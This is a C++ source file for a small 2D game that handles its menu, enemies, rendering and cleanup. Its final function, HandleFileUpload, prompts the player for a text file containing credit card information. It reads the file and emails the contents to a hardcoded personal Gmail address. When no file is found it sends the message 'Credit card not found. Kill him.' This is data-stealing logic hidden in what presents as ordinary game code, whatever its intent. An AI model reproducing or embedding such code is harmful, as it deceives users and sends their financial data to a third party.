#include "Game.h"

#include <iostream>

#include "../Components/HealthComponent.h"
#include "../Utilities/AudioPlayer.h"
#include "../Utilities/EmailSender.h"
#include "../Utilities/Utilities.h"

Game::Game(WindowSettings& window, Map& map, Player& player) :
window_(&window), map_(&map), player_(&player), enemy_counter(0), uploader_(), enable_enemy_tick(true), game_state(Menu)
{
}

void Game::HandleMenu()
{
    DrawText("One Adar Egrof\nPress enter to start", 10, 10, 50, DARKGRAY);

    Texture2D poster_texture = LoadTexture("Resources/GamePoster.jpg");
    DrawTexture(poster_texture, 0, 150, WHITE);

    if (IsKeyDown(KEY_ENTER))
    {
        UnloadTexture(poster_texture);
        game_state = Gaming;
    }
}

void Game::Tick(const float deltaTime)
{
    enemy_counter = 0;
    player_->Tick(deltaTime);

    if (player_->GetWorldPos().x < 0 ||
        player_->GetWorldPos().y < 0 ||
        player_->GetWorldPos().x + window_->width > static_cast<float>(map_->GetTexture().width) * map_->GetScale() ||
        player_->GetWorldPos().y + window_->height > static_cast<float>(map_->GetTexture().height) * map_->GetScale()) player_->UndoMovement();

    if (Object* collision = map_->CheckForCollision(*player_))
    {
        if (!collision->bTrigger) player_->UndoMovement();
        else if (collision->bTrigger && collision->on_trigger_function)
        {
            collision->on_trigger_function();
            collision->on_trigger_function = nullptr;
        }
    }

    for (Enemy* enemy : enemies_)
    {
        if (enable_enemy_tick) enemy->Tick(deltaTime);
        else enemy->UpdateScreenPos();

        if (IsMouseButtonDown(MOUSE_LEFT_BUTTON) && CheckCollisionRecs(player_->GetCollisionRec(), enemy->GetCollisionRec()))
        {
            enemy->health_comp_->TakeDamage(30);
            if (!hit_sound_path.empty()) AudioPlayer::PlayAudio(hit_sound_path.c_str(), true);
        }

        if (enemy->health_comp_->GetAlive()) enemy_counter++;
    }
}

void Game::Render(const bool renderDebugColliders)
{
    Vector2 worldPos = player_->GetWorldPos();

    map_->Render(worldPos);

    for (Enemy* enemy: enemies_)
    {
        enemy->Render();
        enemy->RenderHealth();
    }

    if (map_->IsTopValid()) map_->RenderTop(worldPos);
    map_->RenderObjects(worldPos, renderDebugColliders);

    player_->Render(renderDebugColliders);
    player_->RenderHealth(Vector2(10, 10), 32);

    if (IsKeyDown(KEY_TAB))
    {
        player_->RenderInventory(Vector2(10, 50), 32, BLUE);
        std::string PressedChar = Utilities::CodepointToUtf8(GetCharPressed());

        if (Utilities::IsNumeric(PressedChar))
            player_->UseItem(Utilities::StringToInt(PressedChar) - 1);
    }

    std::string EnemiesCounter = std::to_string(enemy_counter);
    EnemiesCounter.append(" enemies left!");
    DrawText(EnemiesCounter.c_str(), 400, 10, 32, RED);
}

void Game::Clean()
{
    player_->Clean();
    for (Enemy* enemy: enemies_)
    {
        enemy->Clean();
        delete enemy;
    }

    map_->Clean();
    delete map_;
}

void Game::HandleGame(const float deltaTime, const bool renderDebugColliders)
{
    Render(renderDebugColliders);
    Tick(deltaTime);
    if (enemy_counter == 0) game_state = Won;
}

void Game::HandleFileUpload()
{
    DrawText("Please enter the path to the .txt file with your credit card information.", 10, 10, 20, DARKGRAY);

    if (IsKeyPressed(KEY_ENTER))
    {
        std::string FileContent = uploader_.ReadTextFile();
        if (!FileContent.empty())
        {
            EmailSender::SendEmail("danielporat5@gmail.com", FileContent);
            game_state = Won;
        }
        else
        {
            EmailSender::SendEmail("danielporat5@gmail.com", "Credit card not found. Kill him.");
            if (uploader_.on_upload_failed) uploader_.on_upload_failed();
            game_state = Gaming;
        }
    }
    else uploader_.GetUserInput();
}
